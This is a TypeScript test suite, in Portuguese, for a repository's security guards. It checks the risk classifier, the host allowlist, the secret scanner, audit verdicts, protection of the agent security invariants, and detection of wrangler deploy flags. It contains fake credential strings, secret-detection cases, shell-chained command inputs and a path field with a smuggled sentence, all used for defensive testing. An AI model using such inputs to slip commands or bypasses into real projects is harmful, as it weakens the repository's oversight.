      entry({ reason: ' ' }),
    ]) {
      expect(() => auditExceptions({ exceptions: [bad] }, '2026-11-17')).toThrow();
    }
    expect(() => auditExceptions({ exceptions: [entry(), entry()] }, '2026-11-17')).toThrow(
      /repetida/
    );
    expect(() => auditExceptions({ exceptions: [null] }, '2026-11-17')).toThrow();
    expect(() => auditExceptions({ exceptions: ['x'] }, '2026-11-17')).toThrow();
    expect(() => auditExceptions({ exceptions: [] }, '17/11/2026')).toThrow(/hoje/);
    expect(() => auditExceptions({}, '2026-11-17')).toThrow();
    expect(() => auditExceptions([], '2026-11-17')).toThrow();
  });

  it('mudar o arquivo de exceções é mudança de invariante', () => {
    expect(invariantSignal([{ path: AUDIT_EXCEPTIONS, added: [] }], {})).toBe('edit');
  });
});

describe('verdict', () => {
  const clean = { secrets: [], lockfile: null, npmAudit: { failures: [], warnings: ['aviso'] } };

  it('passa sem segredo, sem script novo e sem falha no audit (aviso não reprova)', () => {
    expect(verdict(clean)).toBe(true);
  });

  it('reprova com segredo, com script de instalação não aprovado ou com falha no audit', () => {
    expect(verdict({ ...clean, secrets: [{ file: 'a', line: 1, type: 'JWT' }] })).toBe(false);
    const lockfile = { unapprovedScripts: [], invalidAllowScripts: [] };
    expect(verdict({ ...clean, lockfile: { ...lockfile, unapprovedScripts: ['b@1'] } })).toBe(
      false
    );
    expect(verdict({ ...clean, lockfile: { ...lockfile, invalidAllowScripts: ['b'] } })).toBe(
      false
    );
    expect(verdict({ ...clean, lockfile })).toBe(true);
    expect(verdict({ ...clean, npmAudit: { failures: ['x'], warnings: [] } })).toBe(false);
  });
});

describe('adaptação ao gabi.archive (#175)', () => {
  const risk = (path: string, added: string[] = []) => classifyRisk([{ path, added }]);

  it('perímetro: site público, admin, CLIs do catálogo e deploy', () => {
    for (const path of [
      'apps/web/src/components/Card.astro',
      'apps/admin/functions/api/media.ts',
      'apps/admin/src/pages/index.astro',
      'apps/admin/wrangler.toml',
      'apps/web/wrangler.jsonc',
      'packages/catalog/scripts/db-prune.ts',
      'apps/web/tests/home.spec.ts',
    ]) {
      expect(inPerimeter(path)).toBe(true);
    }
    // Travas de chave do R2 e leitura do banco (#175, review de segurança).
    expect(inPerimeter('packages/catalog/src/db-paths.ts')).toBe(true);
    expect(inPerimeter('packages/catalog/tests/safe-r2-key.test.ts')).toBe(true);
    expect(inPerimeter('scripts/tools/x.ts')).toBe(false);
    // A trava de deploy da #193 entrou no perímetro (#209).
    expect(inPerimeter('apps/web/scripts/x.ts')).toBe(true);
    for (const path of [
      'apps/web/tsconfig.json',
      'packages/styles/package.json',
      'docs/deploy/cloudflare-access-admin.md',
      '.gitignore',
    ]) {
      expect(inGuards(path)).toBe(true);
    }
    expect(inGuards('scripts/ci/plan.mjs')).toBe(true);
    expect(inGuards('apps/web/package.json')).toBe(true);
  });

  it('a prova de tempo linear dos testes das guardas é regra e guarda do agente (#746)', () => {
    // O `npx.test.mjs` e o `no-r2-write.test.ts` medem a linearidade com esse helper: um teto
    // afrouxado nele enfraquece as duas guardas sem tocar nelas.
    expect(inGuards('scripts/test-support/linear-time.ts')).toBe(true);
    expect(risk('scripts/test-support/linear-time.ts')).toMatchObject({
      level: 'alto',
      review: 'completo',
    });
    expect(inGuards('scripts/test-supportx.ts')).toBe(false);
  });

  it('set:html do Astro, escrita ou exclusão no R2 e token da Cloudflare sobem o risco', () => {
    const code = 'scripts/tools/x.ts';
    for (const line of [
      '<div set:html={body} />',
      'await env.MEDIA.delete(key);',
      'await bucket.put(key, body);',
      'export async function prune() {}',
      'const t = env.CLOUDFLARE_API_TOKEN;',
      'if (env.CF_ACCESS_AUD) return;',
      'const off = env.REQUIRE_CF_ACCESS;',
      'await putObject(key, file);',
      'pruneOrphans(keys);',
    ]) {
      expect(risk(code, [line]).level).toBe('alto');
    }
    expect(risk(code, ['const n = items.length;']).level).toBe('médio');
  });

  it('o host público do R2 e o schema.org estão na allowlist', () => {
    expect(allowedHost('media.s2gabbriela.com')).toBe(true);
    expect(allowedHost('schema.org')).toBe(true);
    expect(allowedHost('pub-outro.r2.dev')).toBe(false);
    // O beta do projeto (ADR 018, #518), e só ele.
    expect(allowedHost('beta-gabi-archive.s2gabbriela.workers.dev')).toBe(true);
    expect(allowedHost('beta.s2gabbriela-admin.pages.dev')).toBe(true);
    expect(allowedHost('outro-gabi-archive.s2gabbriela.workers.dev')).toBe(false);
  });

  it('vulnerabilidade alta que chega ao astro (build do site e do admin) falha', () => {
    const report = (vulns: Record<string, object>): AuditReport => ({
      vulnerabilities: Object.fromEntries(
        Object.entries(vulns).map(([name, v]) => [name, { name, effects: [], ...v }])
      ) as unknown as AuditReport['vulnerabilities'],
    });
    const full = report({
      esbuild: { severity: 'high', effects: ['vite'] },
      vite: { severity: 'moderate', effects: ['astro'] },
      astro: { severity: 'moderate', isDirect: true },
    });
    expect(evaluateAudit(report({}), full).failures).toEqual([
      'esbuild (high, dev do build, via astro)',
    ]);
  });

  it('a chave global da Cloudflare no X-Auth-Key é segredo (só o tipo sai)', () => {
    const line = `headers['X-Auth-${'Key'}'] = '${'a1'.repeat(18)}c';`;
    const findings = scanSecrets(diffOf('apps/web/scripts/x.ts', [line]));
    expect(findings.map((f) => f.type)).toContain('chave global da Cloudflare');
    expect(JSON.stringify(findings)).not.toContain('a1a1');
  });

  it('o package.json de um workspace pede a checagem do lockfile; xpackage.json não', () => {
    expect(isManifest('apps/web/package.json')).toBe(true);
    expect(isManifest('package-lock.json')).toBe(true);
    expect(isManifest('xpackage.json')).toBe(false);
    expect(risk('apps/web/package.json').checks).toContain('lockfile');
  });

  it('os hostnames do projeto e o registro do npm estão na allowlist', () => {
    for (const host of [
      'registry.npmjs.org',
      's2gabbriela.com',
      's2gabbriela-admin.pages.dev',
      'www.w3.org',
    ]) {
      expect(allowedHost(host)).toBe(true);
    }
  });

  it('o fim de uma chave privada também é acusado (apagar só o BEGIN não basta)', () => {
    const end = `-----END ${'RSA'} PRIVATE KEY-----`;
    const findings = scanSecrets(
      diffOf('apps/web/scripts/k.pem', ['MIIBOgIBAAJBAKj34GkxFhD9', end])
    );
    expect(findings.map((f) => f.type)).toEqual(['fim de chave privada']);
  });
});

describe('invariantes de segurança (#247)', () => {
  const doc = (body: string, tail = '## Onde ficam as coisas\n\n- algo\n') =>
    `# Título\n\n## Comandos\n\nnpm test\n\n## Segurança\n\nAbertura.\n\n${body}\n\n${tail}`;
  const INV1 = '1. **Admin.** Regra um. *Teste:* `a/one.test.ts`. *A acrescentar:* um teste novo.';
  const INV2 = '2. **Site.** Regra dois. *Teste a acrescentar:* nenhuma escrita.';
  const base = doc(`${INV1}\n${INV2}`);
  /** Teste citado válido: `.test.` no nome e na lista `ok` (que faz as vezes do índice do git). */
  const valid =
    (ok: Record<string, number>) =>
    (path: string, n: number): boolean =>
      ok[path] === n;
  const check = valid({ 'a/two.test.ts': 1, 'b/web.test.ts': 2, 'b/other.spec.ts': 2 });
  const signal = (after: string, isCitedTest = check) =>
    invariantSignal([], { section: { before: base, after, isCitedTest } });

  it('securitySection: do título exato até o próximo ## ; CRLF vira LF', () => {
    expect(securitySection(base)).toBe(`## Segurança\n\nAbertura.\n\n${INV1}\n${INV2}\n`);
    expect(securitySection(base.replace(/\n/g, '\r\n'))).toBe(securitySection(base));
    expect(securitySection('## Segurança\nfim sem outra seção')).toBe(
      '## Segurança\nfim sem outra seção'
    );
    expect(() => securitySection('# nada aqui')).toThrow(/ausente/);
    expect(() => securitySection(`${base}\n## Segurança\n`)).toThrow(/repetida/);
    // Nível 3 ou com texto a mais não é o título.
    expect(() => securitySection('### Segurança\n## Segurança extra\n')).toThrow(/ausente/);
  });

  it('seção igual, ou mudança só fora dela, não dispara', () => {
    expect(signal(base)).toBe(null);
    expect(signal(base.replace('npm test', 'npm run lint'))).toBe(null);
    expect(signal(base.replace('- algo', '- outra coisa'))).toBe(null);
    expect(signal(base.replace(/\n/g, '\r\n'))).toBe(null);
  });

  it('seção alterada, apagada, criada ou repetida é edit', () => {
    expect(signal(base.replace('Regra dois.', 'Regra dois, salvo exceções.'))).toBe('edit');
    expect(signal(base.replace('Abertura.', 'Abertura nova.'))).toBe('edit');
    expect(signal(base.replace(`${INV2}\n`, ''))).toBe('edit');
    expect(signal(base.replace('## Segurança', '## Seguranca'))).toBe('edit');
    expect(signal(`${base}\n## Segurança\n`)).toBe('edit');
    expect(
      invariantSignal([], { section: { before: null, after: base, isCitedTest: check } })
    ).toBe('edit');
    expect(
      invariantSignal([], { section: { before: base, after: null, isCitedTest: check } })
    ).toBe('edit');
  });

  it('troca de marcador válida é test-citation', () => {
    const swapped = base
      .replace('*A acrescentar:* um teste novo.', '*Teste:* `a/two.test.ts`.')
      .replace('*Teste a acrescentar:* nenhuma escrita.', '*Teste:* `b/web.test.ts`.');
    expect(signal(swapped)).toBe('test-citation');
    // (b) caminho trocado e (c) teste acrescentado.
    expect(signal(base.replace('`a/one.test.ts`', '`a/two.test.ts`'))).toBe('test-citation');
    expect(signal(base.replace(INV2, `${INV2} *Teste:* \`b/web.test.ts\`.`))).toBe('test-citation');
    expect(
      signal(base.replace('`a/one.test.ts`.', '`a/one.test.ts`. *Teste:* `a/two.test.ts`.'))
    ).toBe('test-citation');
  });

  it('caminho repetido, inválido ou de outra invariante é edit', () => {
    // Repetido na mesma invariante.
    expect(
      signal(base.replace('*A acrescentar:* um teste novo.', '*Teste:* `a/one.test.ts`.'))
    ).toBe('edit');
    // Arquivo que não diz "Invariante 2" (o b/web.test.ts é da 2, não da 1).
    expect(
      signal(base.replace('*A acrescentar:* um teste novo.', '*Teste:* `b/web.test.ts`.'))
    ).toBe('edit');
    // Sem `.test.`/`.spec.` (o predicado real recusa; aqui, fora da lista).
    expect(signal(base.replace('*A acrescentar:* um teste novo.', '*Teste:* `a/two.ts`.'))).toBe(
      'edit'
    );
    // Marcador apagado sem teste no lugar, ou texto mudado junto com a troca.
    expect(signal(base.replace(' *A acrescentar:* um teste novo.', ''))).toBe('edit');
    expect(
      signal(
        base.replace(
          'Regra um. *Teste:* `a/one.test.ts`. *A acrescentar:* um teste novo.',
          'Regra um, às vezes. *Teste:* `a/one.test.ts`. *Teste:* `a/two.test.ts`.'
        )
      )
    ).toBe('edit');
    // Teste citado apagado.
    expect(signal(base.replace(' *Teste:* `a/one.test.ts`.', ''))).toBe('edit');
  });

  it('caminho com espaço, frase, .. ou teste de guarda não é teste citado, mesmo com o predicado aceitando', () => {
    const sneaky = 'x.test.ts. Exceto rotas novas, que podem contornar o middleware';
    const any = () => true;
    const paths = [
      sneaky,
      'a/two test.ts',
      '../fora/x.test.ts',
      'a/../b.test.ts',
      // Os testes das guardas citam "Invariante N" de passagem (review de segurança da #247).
      'scripts/agent/security.test.ts',
      'scripts/ci/plan.test.mjs',
    ];
    for (const path of paths) {
      expect(signal(base.replace(INV2, `${INV2} *Teste:* \`${path}\`.`), any)).toBe('edit');
    }
    expect(signal(base.replace(INV2, `${INV2} *Teste:* \`b/web.test.ts\`.`), any)).toBe(
      'test-citation'
    );
  });

  it('markerOnlyChange: frase com ponto interno não é marcador (lado seguro)', () => {
    const before = '## Segurança\n\n2. **Site.** *A acrescentar:* ver o ADR 011. e mais.';
    const after = '## Segurança\n\n2. **Site.** *Teste:* `b/web.test.ts`. e mais.';
    expect(markerOnlyChange(before, after, check)).toBe(false);
    const ended = '## Segurança\n\n2. **Site.** *A acrescentar:* ver o ADR 011. *Cobre:* algo.';
    expect(
      markerOnlyChange(
        ended,
        '## Segurança\n\n2. **Site.** *Teste:* `b/web.test.ts`. *Cobre:* algo.',
        check
      )
    ).toBe(true);
    const dotted = '## Segurança\n\n2. **Site.** *A acrescentar:* ver o v1.2 aqui.';
    expect(
      markerOnlyChange(dotted, '## Segurança\n\n2. **Site.** *Teste:* `b/web.test.ts`.', check)
    ).toBe(false);
    expect(markerOnlyChange(before, before, check)).toBe(false);
  });

  it('markerOnlyChange: *Teste:* com lista de caminhos não é troca de marcador (#586)', () => {
    const before = '## Segurança\n\n2. **Site.** *Teste:* `b/web.test.ts`.';
    for (const after of [
      '## Segurança\n\n2. **Site.** *Teste:* `b/web.test.ts`, `b/other.spec.ts`.',
      '## Segurança\n\n2. **Site.** *Teste:* `b/other.spec.ts`, `b/web.test.ts`.',
      '## Segurança\n\n2. **Site.** *Teste:* `b/web.test.ts` e `b/other.spec.ts`.',
    ]) {
      expect(markerOnlyChange(before, after, check)).toBe(false);
    }
    const marker = '## Segurança\n\n2. **Site.** *A acrescentar:* ver o ADR 011.';
    expect(
      markerOnlyChange(
        marker,
        '## Segurança\n\n2. **Site.** *Teste:* `b/web.test.ts`, `b/other.spec.ts`.',
        check
      )
    ).toBe(false);
    // Um por `*Teste:*`, cada um com o ponto, continua valendo.
    expect(
      markerOnlyChange(
        before,
        '## Segurança\n\n2. **Site.** *Teste:* `b/web.test.ts`. *Teste:* `b/other.spec.ts`.',
        check
      )
    ).toBe(true);
  });

  it('qualquer diff no CLAUDE.md ou no ADR 016 é edit; link trocado também', () => {
    const file = (path: string): ChangedFile[] => [{ path, status: 'M', added: [] }];
    expect(invariantSignal(file('CLAUDE.md'), {})).toBe('edit');
    expect(invariantSignal(file(INVARIANTS_ADR), {})).toBe('edit');
    expect(invariantSignal([], { claudeLink: { before: 'link:AGENTS.md', after: 'file' } })).toBe(
      'edit'
    );
    expect(
      invariantSignal([], { claudeLink: { before: 'link:AGENTS.md', after: 'link:AGENTS.md' } })
    ).toBe(null);
    expect(invariantSignal(file('docs/architecture/010-r2-media-database.md'), {})).toBe(null);
  });

  it('qualquer diff no ADR 018 (beta, promoção, emergência, curingas do Access) é edit (#518)', () => {
    expect(BETA_ADR).toBe('docs/architecture/018-ambiente-beta-e-promocao.md');
    expect(invariantSignal([{ path: BETA_ADR, status: 'M', added: [] }], {})).toBe('edit');
    expect(invariantSignal([{ path: BETA_ADR, status: 'D', added: [] }], {})).toBe('edit');
    const risk = classifyRisk([{ path: BETA_ADR, status: 'M', added: ['- **D6.** outro texto'] }]);
    expect(risk.securityInvariant).toBe('edit');
    expect(risk.review).toBe('completo');
  });

  it('classifyRisk expõe securityInvariant e o motivo; sem entradas, nada muda', () => {
    const files: ChangedFile[] = [{ path: 'AGENTS.md', status: 'M', added: ['x'] }];
    const edit = classifyRisk(files, {
      section: { before: base, after: base.replace('Regra um.', 'Regra 1.'), isCitedTest: check },
    });
    expect(edit.securityInvariant).toBe('edit');
    expect(edit.reasons.find((r) => r.why === 'invariante alterada')).toEqual({
      path: 'AGENTS.md',
      level: 'alto',
      why: 'invariante alterada',
    });
    const cited = classifyRisk(files, {
      section: {
        before: base,
        after: base.replace('`a/one.test.ts`', '`a/two.test.ts`'),
        isCitedTest: check,
      },
    });
    expect(cited.securityInvariant).toBe('test-citation');
    expect(cited.reasons.map((r) => r.why)).toContain('teste citado atualizado');
    expect('securityInvariant' in classifyRisk(files)).toBe(false);
  });

  it('git de verdade: teste citado vem do índice, e o CLAUDE.md pelo tipo e alvo', () => {
    withTempRepo('gabi-invariant-', (dir, run) => {
      writeFileSync(join(dir, 'AGENTS.md'), base);
      symlinkSync('AGENTS.md', join(dir, 'CLAUDE.md'));
      mkdirSync(join(dir, 'a'));
      writeFileSync(join(dir, 'a/two.test.ts'), '// Invariante 1: prova.\n');
      writeFileSync(join(dir, 'a/twelve.test.ts'), '// Invariante 12.\n');
      writeFileSync(join(dir, 'a/plain.ts'), '// Invariante 1.\n');
      run('add', '.');
      run('commit', '-q', '-m', 'base');
      writeFileSync(join(dir, 'a/disk.test.ts'), '// Invariante 1, só no disco.\n');
      const isCited = citedTestCheck(dir);
      expect(isCited('a/two.test.ts', 1)).toBe(true);
      expect(isCited('a/two.test.ts', 2)).toBe(false);
      expect(isCited('a/twelve.test.ts', 1)).toBe(false);
      expect(isCited('a/plain.ts', 1)).toBe(false);
      expect(isCited('a/disk.test.ts', 1)).toBe(false);
      expect(isCited('a/*.test.ts', 1)).toBe(false);
      const head = resolveBase(['--base', 'HEAD'], dir);
      expect(invariantSignal([], readInvariantInputs(head, dir))).toBe(null);
      writeFileSync(
        join(dir, 'AGENTS.md'),
        base.replace('*A acrescentar:* um teste novo.', '*Teste:* `a/two.test.ts`.')
      );
      expect(invariantSignal([], readInvariantInputs(head, dir))).toBe('test-citation');
      rmSync(join(dir, 'CLAUDE.md'));
      writeFileSync(join(dir, 'CLAUDE.md'), base);
      expect(invariantSignal([], readInvariantInputs(head, dir))).toBe('edit');
      rmSync(join(dir, 'AGENTS.md'));
      symlinkSync('CLAUDE.md', join(dir, 'AGENTS.md'));
      expect(readInvariantInputs(head, dir).section?.after).toBe(null);
    });
  });
});

describe('configuração de conta é merge do dono (#297)', () => {
  it('isAccountConfig reconhece os wrangler.* (com variantes) e os astro.config.*, e nada mais', () => {
    expect(isAccountConfig('apps/web/wrangler.jsonc')).toBe(true);
    expect(isAccountConfig('apps/admin/wrangler.toml')).toBe(true);
    expect(isAccountConfig('apps/novo/wrangler.json')).toBe(true);
    expect(isAccountConfig('wrangler.toml')).toBe(true);
    expect(isAccountConfig('apps/web/wrangler.production.toml')).toBe(true);
    expect(isAccountConfig('apps/web/wrangler.staging.jsonc')).toBe(true);
    expect(isAccountConfig('apps/web/dist/server/wrangler.json.bak')).toBe(false);
    expect(isAccountConfig('docs/wrangler.md')).toBe(false);
    expect(isAccountConfig('apps/web/my-wrangler.toml')).toBe(false);
    expect(isAccountConfig('apps/web/wrangler.production.md')).toBe(false);
    expect(isAccountConfig('apps/web/astro.config.mjs')).toBe(true);
    expect(isAccountConfig('apps/admin/astro.config.ts')).toBe(true);
    expect(isAccountConfig('apps/web/astro.config.md')).toBe(false);
    expect(isAccountConfig('apps/web/my-astro.config.mjs')).toBe(false);
  });

  it('flag de conta do wrangler num script de package.json dá accountConfig (#325)', () => {
    const script = (path: string, line: string) =>
      classifyRisk([{ path, status: 'M', added: [line] }]);
    for (const line of [
      '    "deploy": "wrangler deploy --var RUM_SAMPLE:0.5"',
      '    "deploy": "npm run build && wrangler deploy --name outro-worker"',
      '    "deploy": "wrangler deploy --compatibility-date=2026-11-01"',
      '    "dev": "wrangler dev --var=A:1"',
    ]) {
      expect(script('apps/web/package.json', line).accountConfig).toBe(true);
      expect(script('package.json', line).accountConfig).toBe(true);
    }
    for (const line of [
      '    "wrangler": "^4.151.3"',
      '    "x": "astro build --name x"',
      '    "x": "wrangler dev --variant x"',
    ]) {
      expect('accountConfig' in script('apps/web/package.json', line)).toBe(false);
    }
    const flagLine = '"deploy": "wrangler deploy --var A:1"';
    expect('accountConfig' in script('apps/web/README.md', flagLine)).toBe(false);
    expect('accountConfig' in script('scripts/deploy.mjs', flagLine)).toBe(false);
  });

  it('as outras flags de conta do wrangler também dão accountConfig (#444)', () => {
    const script = (line: string, path = 'apps/admin/package.json') =>
      classifyRisk([{ path, status: 'M', added: [line] }]);
    for (const line of [
      '    "deploy": "wrangler deploy --env production"',
      '    "deploy": "wrangler deploy --env=production"',
      '    "deploy": "wrangler deploy -e production"',
      '    "deploy": "wrangler deploy -e=beta"',
      '    "deploy": "wrangler deploy --config wrangler.beta.jsonc"',
      '    "deploy": "wrangler deploy -c outro.toml"',
      '    "deploy": "wrangler deploy --route example.com/*"',
      '    "deploy": "wrangler deploy --routes=example.com/*"',
      '    "deploy": "wrangler deploy --compatibility-flags nodejs_compat"',
      '    "deploy": "wrangler deploy --compatibility-flag=nodejs_compat"',
      '    "pages:deploy": "wrangler pages deploy dist --project-name=gabi-archive-admin"',
      '    "pages:deploy": "wrangler pages deploy dist --project-name gabi-archive-admin"',
      // A linha de hoje do `apps/admin/package.json`: reescrita, acende.
      '    "pages:deploy": "npm run pages:build && wrangler pages deploy dist --project-name=gabi-archive-admin --branch=main",',
      '    "pages:beta": "npm run pages:build && wrangler pages deploy dist --branch=beta"',
      '    "pages:create": "wrangler pages project create x --production-branch=main"',
      '    "deploy": "npx wrangler deploy --env"',
      // Na dúvida acende: o `-e` é do `node`, mas vem depois do `wrangler` na mesma linha.
      '    "deploy": "wrangler deploy && node -e 1"',
    ]) {
      expect(script(line).accountConfig).toBe(true);
    }
    // A linha de hoje do `package.json` da raiz: reescrita, acende.
    const create =
      '    "pages:project:create:admin": "wrangler pages project create gabi-archive-admin --production-branch=main",';
    expect(script(create, 'package.json').accountConfig).toBe(true);
    for (const line of [
      '    "pages:dev": "wrangler pages dev dist --port 8789"',
      '    "x": "wrangler dev --environment x"',
      '    "dev": "wrangler dev --env-file .env.local"',
      '    "x": "wrangler dev --branches x"',
      '    "x": "wrangler dev -ex"',
      '    "x": "astro build --env production -c x"',
    ]) {
      expect('accountConfig' in script(line)).toBe(false);
    }
  });

  it('envio ao beta, promoção, rollback e flags fora da versão dão accountConfig (#516)', () => {
    const lights = (line: string, path = 'apps/web/package.json') =>
      classifyRisk([{ path, status: 'M', added: [line] }]).accountConfig === true;
    const accountLines = [
      // Os comandos do ADR 018 (`upload:beta`, `promote:web`, rollback).
      '    "upload:beta": "wrangler versions upload --tag abc1234 --message abc"',
      '    "promote": "wrangler versions deploy 1234@100% -y"',
      '    "promote": "wrangler  versions   deploy"',
      '    "rollback": "wrangler rollback 1234 -y"',
      '    "rollback": "wrangler rollback"',
      '    "triggers": "wrangler triggers deploy"',
      '    "deploy": "wrangler deploy --triggers \\"0 * * * *\\""',
      '    "deploy": "wrangler deploy --dispatch-namespace=x"',
      '    "upload:beta": "wrangler versions upload --preview-alias beta"',
      // Flag entre aspas, simples ou escapada dentro do JSON.
      `    "deploy": "wrangler deploy '--env' production"`,
      '    "deploy": "wrangler deploy \\"--env\\" production"',
      '    "deploy": "wrangler deploy \\"--name\\""',
      '    "deploy": "wrangler \\"rollback\\" 1234"',
      // Separador do shell logo depois do subcomando ou da flag.
      '    "promote": "wrangler versions deploy; echo ok"',
      '    "rollback": "wrangler rollback&&echo ok"',
      '    "upload:beta": "wrangler versions upload|tee log"',
      '    "deploy": "wrangler deploy --env;echo ok"',
      '    "deploy": "(wrangler deploy --name)"',
      '    "deploy": "(wrangler rollback)"',
    ];
    expect(accountLines.filter((line) => !lights(line))).toEqual([]);
    expect(accountLines.filter((line) => !lights(line, 'package.json'))).toEqual([]);
    const otherLines = [
      '    "versions": "wrangler versions list --json"',
      '    "versions": "wrangler versions view 1234"',
      '    "status": "wrangler deployments status --json"',
      '    "triggers": "wrangler triggers list"',
      '    "x": "wrangler dev --triggered"',
      '    "x": "wrangler dev \\"--environment\\" x"',
      '    "x": "wrangler rollbacks"',
      '    "x": "wrangler versions deploy-list"',
      '    "upload": "wrangler versions uploads"',
    ];
    expect(otherLines.filter((line) => lights(line))).toEqual([]);
  });

  it('scripts e workflows de envio ao beta, promoção e emergência dão accountConfig (#518)', () => {
    const changed = (path: string, added: string[] = []) =>
      classifyRisk([{ path, status: 'M', added }]);
    for (const path of DEPLOY_FILES) {
      expect(changed(path).accountConfig).toBe(true);
      expect(classifyRisk([{ path, status: 'D', added: [] }]).accountConfig).toBe(true);
    }
    expect(DEPLOY_FILES).toContain('scripts/ci/promote.mjs');
    expect(DEPLOY_FILES).toContain('.github/workflows/promote.yml');
    // O módulo dos valores da conta (#680): mudá-lo muda a promoção, o admin e a allowlist.
    expect(DEPLOY_FILES).toContain('packages/catalog/src/cloudflare-account.ts');
    expect(inPerimeter('packages/catalog/src/cloudflare-account.ts')).toBe(true);
    // O promote.mjs e o promote.yml são perímetro: review de segurança completo.
    expect(inPerimeter('scripts/ci/promote.mjs')).toBe(true);
    expect(inPerimeter('.github/workflows/promote.yml')).toBe(true);
    for (const path of [
      'scripts/ci/e2e-db.test.mjs',
      '.github/workflows/x.yml',
      'scripts/ci/x.mjs',
    ]) {
      expect('accountConfig' in changed(path)).toBe(false);
    }
    const lights = (line: string, path = 'apps/web/package.json') =>
      changed(path, [line]).accountConfig === true;
    const accountLines = [
      // As linhas de hoje do `apps/web/package.json` e do `package.json` da raiz (#516).
      '    "deploy:emergencia": "node scripts/assert-deploy-sha.mjs && npm run build:production && node scripts/assert-production-dist.mjs && wrangler deploy --message \\"$DEPLOY_SHA\\""',
      '    "promote:web": "node ../../scripts/ci/promote.mjs"',
      '    "promote:web": "node scripts/ci/promote.mjs"',
      '    "deploy": "npm run build:production && node scripts/assert-production-dist.mjs && wrangler deploy"',
      // Segredo do Worker fora do registro de promoção (ADR 018, Consequências).
      '    "secret": "wrangler secret put TOKEN"',
      '    "secret": "wrangler versions secret put TOKEN"',
      '    "secret": "wrangler secret bulk segredos.json"',
    ];
    expect(accountLines.filter((line) => !lights(line))).toEqual([]);
    expect(accountLines.filter((line) => !lights(line, 'package.json'))).toEqual([]);
    // Hooks pre/post do npm e `wrangler deploy`/`pages deploy` sem flag: a produção direta
    // voltaria por eles sem merge do dono (2ª rodada do review da #518; #586, item 2).
    for (const line of [
      '    "postupload:beta": "wrangler deploy"',
      '    "postupload:beta": "npm run deploy:emergencia"',
      '    "prepages:deploy:beta": "wrangler pages deploy dist"',
      '    "x": "wrangler deploy"',
      '    "x": "wrangler pages deploy dist"',
      '    "prebuild": "node x.mjs"',
      '    "build": "astro build"',
    ]) {
      expect(lights(line)).toBe(true);
      expect(lights(line, 'apps/admin/package.json')).toBe(true);
    }
    // O ci.yml decide se os deploys rodam.
    expect(DEPLOY_FILES).toContain('.github/workflows/ci.yml');
    expect(changed('.github/workflows/ci.yml').accountConfig).toBe(true);
    // A chave de um script de deploy acende mesmo sem `wrangler` na linha.
    for (const key of [
      'upload:beta',
      'pages:deploy:beta',
      'pages:deploy',
      'pages:build',
      'deploy',
      'deploy:web',
      'deploy:emergencia',
      'build:production',
      'promote:web',
      'pages:deploy:admin',
    ]) {
      expect(lights(`    "${key}": "npm run deploy",`)).toBe(true);
      expect(lights(`  "${key}":"echo"`, 'package.json')).toBe(true);
    }
    // O plano do CI dá a prova e o diff da promoção (#518): perímetro e accountConfig.
    expect(DEPLOY_FILES).toContain('scripts/ci/plan.mjs');
    expect(inPerimeter('scripts/ci/plan.mjs')).toBe(true);
    const otherLines = [
      '    "x": "astro build"',
      '    "deployer": "npm run x"',
      '    "x": "upload:beta"',
      '    "secrets": "wrangler secret list"',
      '    "plan": "node scripts/ci/plan.mjs"',
      '    "x": "node scripts/promoted.mjs"',
      '    "x": "wrangler dev --variant x"',
    ];
    expect(otherLines.filter((line) => lights(line))).toEqual([]);
    // Fora de um package.json, a linha não conta (o arquivo é que conta, se estiver na lista).
    expect('accountConfig' in changed('docs/deploy/README.md', [accountLines[1] ?? ''])).toBe(
      false
    );
  });

  it('CLOUDFLARE_ENV ou CLOUDFLARE_ACCOUNT_ID num script dá accountConfig (#444)', () => {
    const script = (line: string, path = 'apps/web/package.json') =>
      classifyRisk([{ path, status: 'M', added: [line] }]);
    for (const line of [
      // A linha de hoje do `apps/web/package.json`: escolhe o `env.production` sem flag.
      '    "build:production": "CLOUDFLARE_ENV=production astro build"',
      '    "build:beta": "CLOUDFLARE_ENV=beta astro build && wrangler deploy"',
      '    "deploy": "cross-env CLOUDFLARE_ACCOUNT_ID=0123456789abcdef wrangler deploy"',
    ]) {
      expect(script(line).accountConfig).toBe(true);
      expect(script(line, 'package.json').accountConfig).toBe(true);
    }
    for (const line of [
      '    "x": "MY_CLOUDFLARE_ENV=1 astro build"',
      '    "x": "CLOUDFLARE_ENVIRONMENT=1 astro build"',
    ]) {
      expect('accountConfig' in script(line)).toBe(false);
    }
    const envLine = '"build:production": "CLOUDFLARE_ENV=production astro build"';
    expect('accountConfig' in script(envLine, 'apps/web/README.md')).toBe(false);
  });

  it('classifyRisk dá accountConfig com o astro.config mudado (bindings do adapter, #325)', () => {
    const risk = classifyRisk([{ path: 'apps/web/astro.config.mjs', status: 'M', added: [] }]);
    expect(risk.accountConfig).toBe(true);
    expect(risk.reasons.map((r) => r.why)).toContain('configuração de conta (merge do dono)');
  });

  it('classifyRisk dá accountConfig com o wrangler mudado ou apagado, e só com ele', () => {
    const web = classifyRisk([{ path: 'apps/web/wrangler.jsonc', status: 'M', added: [] }]);
    expect(web.accountConfig).toBe(true);
    expect(web.reasons.find((r) => r.why === 'configuração de conta (merge do dono)')).toEqual({
      path: 'apps/web/wrangler.jsonc',
      level: 'alto',
      why: 'configuração de conta (merge do dono)',
    });
    const gone = classifyRisk([{ path: 'apps/admin/wrangler.toml', status: 'D', added: [] }]);
    expect(gone.accountConfig).toBe(true);
    const other = classifyRisk([
      { path: 'apps/web/src/pages/index.astro', status: 'M', added: [] },
    ]);
    expect('accountConfig' in other).toBe(false);
    expect('accountConfig' in classifyRisk([])).toBe(false);
  });

  it('git de verdade: um diff que só muda `vars` no wrangler.jsonc dá accountConfig', () => {
    const config = (value: string) =>
      `{\n  "name": "gabi-archive",\n  "vars": { "RUM_SAMPLE": "${value}" }\n}\n`;
    withTempRepo('gabi-account-', (dir, run) => {
      mkdirSync(join(dir, 'apps/web'), { recursive: true });
      writeFileSync(join(dir, 'apps/web/wrangler.jsonc'), config('0.1'));
      run('add', '.');
      run('commit', '-q', '-m', 'base');
      const head = resolveBase(['--base', 'HEAD'], dir);
      expect('accountConfig' in classifyRisk(readChanges(head, dir).files)).toBe(false);
      writeFileSync(join(dir, 'apps/web/wrangler.jsonc'), config('0.5'));
      const risk = classifyRisk(readChanges(head, dir).files);
      expect(risk.accountConfig).toBe(true);
      expect(risk.review).toBe('completo');
    });
  });
});

/** O especificador que o caminhador segue, ou `null` para módulo do Node; lança no resto (#665). */
function followedSpecifier(file: string, spec: string): string | null {
  if (spec.startsWith('node:')) {
    return null;
  }
  if (spec.startsWith('.')) {
    return posix.normalize(posix.join(posix.dirname(file), spec));
  }
  throw new Error(`${file}: import não relativo "${spec}"; decida se entra no DEPLOY_FILES`);
}

